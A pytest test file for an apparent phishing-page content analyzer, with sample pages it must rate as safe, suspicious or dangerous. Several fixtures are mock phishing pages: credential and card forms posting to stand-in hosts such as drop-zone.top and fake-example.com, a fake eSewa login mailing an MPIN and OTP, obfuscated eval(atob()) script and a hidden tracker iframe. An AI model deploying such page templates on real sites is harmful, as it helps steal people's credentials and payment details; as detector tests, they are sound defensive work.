"""
test_content_analyzer.py - Tests for the AstroWeb page content analyzer (content_analyzer.py).

Two ways to run it:
    pytest -v test_content_analyzer.py      automated tests (PASS/FAIL for every page)
    python test_content_analyzer.py         readable report printed in the terminal
"""

import sys

import pytest

from content_analyzer import MAX_HTML_CHARS, analyze_html

REPORT_KEYS = {"url", "domain", "title", "risk_score", "status", "issues", "findings", "stats", "error"}


# Sample pages: (name, html, page_url, expected status, finding codes that MUST appear)

YOUR_SAMPLE = """
<html>
<head><title>Account Verification</title></head>
<body>
    <h1>Verify your account</h1>
    <p>Confirm your password immediately.</p>
    <form action="https://fake-example.com/collect" method="POST">
        <input type="text" name="username">
        <input type="password" name="password">
        <button type="submit">Login</button>
    </form>
    <iframe src="https://example.com"></iframe>
</body>
</html>
"""

FAKE_ESEWA = """
<html><head><title>eSewa | Login</title></head><body>
  <img src="logo.png" alt="eSewa">
  <h1>Your account has been suspended</h1>
  <form action="mailto:collector@gmail.com">
    <input name="mobile" placeholder="Mobile number">
    <input type="password" name="mpin" placeholder="MPIN">
    <input name="otp" placeholder="Enter OTP">
  </form>
</body></html>
"""

FAKE_BANK_KIT = """
<html><head><title>Secure Banking</title></head>
<body oncontextmenu="return false">
  <p>We noticed unusual activity. Update your payment details within 24 hours.</p>
  <form action="https://drop-zone.top/gate.php">
    <input name="cardnumber"><input name="cvv"><input name="exp_date">
  </form>
  <a href="#">Home</a><a href="#">Help</a><a href="#">Terms</a><a href="#">Privacy</a><a href="">FAQ</a>
  <script>document.write(unescape("%3Cp%3Ehi%3C/p%3E")); eval(atob("YQ=="));</script>
  <iframe src="https://tracker.evil.top" width="0" height="0"></iframe>
</body></html>
"""

REAL_LOGIN = """
<html><head><title>Sign in to GitHub</title></head><body>
  <form action="/session" method="post">
    <input name="login"><input type="password" name="password">
    <input type="hidden" name="authenticity_token" value="abc">
  </form>
</body></html>
"""

NEWS_ARTICLE = """
<html><head><title>Google launches a new phone</title></head><body>
  <h1>Google launches a new phone</h1>
  <p>Experts say you should verify your account settings after updating.</p>
  <iframe src="https://www.youtube.com/embed/abc" width="560" height="315"></iframe>
  <a href="/news">News</a><a href="/tech">Tech</a>
</body></html>
"""

BLOG = """
<html><head><title>My Travel Blog</title></head><body>
  <h1>Trekking in Nepal</h1>
  <form action="/search"><input name="q"></form>
  <script>var msg = "verify your account now";</script>
</body></html>
"""

CASES = [
    ("Your sample page",       YOUR_SAMPLE,   "https://example.com",
     "dangerous", {"secret_to_other_site", "password_field", "scare_wording"}),
    ("Fake eSewa (mailto)",    FAKE_ESEWA,    "https://esewa-np.top/login",
     "dangerous", {"mailto_form", "fake_brand_login", "sensitive_fields"}),
    ("Card-stealing kit",      FAKE_BANK_KIT, "https://secure-bank-np.xyz",
     "dangerous", {"secret_to_other_site", "sensitive_fields", "obfuscated_js",
                   "blocks_inspection", "hidden_iframe", "dead_links"}),
    ("Password over HTTP",     '<form><input type="password"></form>', "http://example.com",
     "suspicious", {"password_over_http"}),

    # False-positive guard: normal pages must stay safe.
    ("Real login (same site)", REAL_LOGIN,    "https://github.com/login",   "safe", {"password_field"}),
    ("News article",           NEWS_ARTICLE,  "https://news.example.com",   "safe", set()),
    ("Blog (scary text only in JS)", BLOG,    "https://myblog.com.np",      "safe", set()),
    ("Empty page",             "",            "https://example.com",        "safe", set()),
    ("Broken HTML",            "<form action=<<<><input type=",  "https://example.com", "safe", set()),
]

INVALID = [
    (None,            "https://example.com"),
    (12345,           "https://example.com"),
    ("<p>hi</p>",     ""),
    ("<p>hi</p>",     None),
    ("<p>hi</p>",     "javascript:alert(1)"),
    ("<p>hi</p>",     "http://[bad"),
]



# Automated tests

@pytest.mark.parametrize("name, html, url, expected_status, expected_codes", CASES, ids=[c[0] for c in CASES])
def test_page_verdict(name, html, url, expected_status, expected_codes):
    result = analyze_html(html, url)
    codes = {f["code"] for f in result["findings"]}
    assert result["status"] == expected_status, (
        f"{name}: expected {expected_status}, got {result['status']} "
        f"(score {result['risk_score']}, findings {sorted(codes)})"
    )
    missing = expected_codes - codes
    assert not missing, f"{name}: missing findings {sorted(missing)}"


def test_your_sample_details():
    result = analyze_html(YOUR_SAMPLE, "https://example.com")
    assert result["title"] == "Account Verification"
    assert result["domain"] == "example.com"
    assert result["stats"]["password_fields"] == 1
    assert "fake-example.com" in " ".join(result["issues"])
    # The iframe points to the SAME site, so it must not be reported as external.
    assert "external_iframe" not in {f["code"] for f in result["findings"]}


@pytest.mark.parametrize("html, url", INVALID)
def test_invalid_input(html, url):
    result = analyze_html(html, url)
    assert result["status"] == "invalid"
    assert result["error"]


@pytest.mark.parametrize("name, html, url, _status, _codes", CASES, ids=[c[0] for c in CASES])
def test_report_shape(name, html, url, _status, _codes):
    result = analyze_html(html, url)
    assert set(result) == REPORT_KEYS
    assert 0 <= result["risk_score"] <= 100
    assert all(f["severity"] in {"high", "medium", "low", "info"} for f in result["findings"])


def test_bytes_input_is_accepted():
    result = analyze_html(YOUR_SAMPLE.encode("utf-8"), "https://example.com")
    assert result["status"] == "dangerous"


def test_huge_page_is_truncated_not_crashing():
    result = analyze_html("<p>x</p>" * (MAX_HTML_CHARS // 4), "https://example.com")
    assert "truncated" in {f["code"] for f in result["findings"]}


def test_uppercase_password_type_is_detected():
    result = analyze_html('<input TYPE="PASSWORD">', "https://example.com")
    assert result["stats"]["password_fields"] == 1

# Readable report:  python test_content_analyzer.py
COLORS = {"safe": "\033[92m", "suspicious": "\033[93m", "dangerous": "\033[91m", "invalid": "\033[90m"}
SEVERITY_ICON = {"high": "[!!]", "medium": "[! ]", "low": "[  ]", "info": "[i ]"}
RESET = "\033[0m"


def _color(status: str) -> str:
    if not sys.stdout.isatty():
        return status.upper()
    return f"{COLORS.get(status, '')}{status.upper()}{RESET}"


def print_report() -> int:
    failures = 0
    for name, html, url, expected, _ in CASES:
        result = analyze_html(html, url)
        ok = result["status"] == expected
        failures += not ok

        print("\nWEBSITE CONTENT ANALYSIS:", name)
        print("-" * 60)
        print(f"Page URL:    {url}")
        print(f"Page Title:  {result['title'] or '(none)'}")
        print(f"Risk Score:  {result['risk_score']}/100")
        print(f"Status:      {_color(result['status'])}   (expected {expected.upper()}: {'PASS' if ok else 'FAIL'})")
        print(f"Stats:       {result['stats']}")
        print("Detected Issues:")
        shown = [f for f in result["findings"] if f["points"]]
        if not shown:
            print("  none")
        for f in shown:
            print(f"  {SEVERITY_ICON[f['severity']]} +{f['points']:<2} {f['message']}")

    total = len(CASES)
    print("\n" + "=" * 60)
    print(f"{total - failures}/{total} pages judged correctly")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(print_report())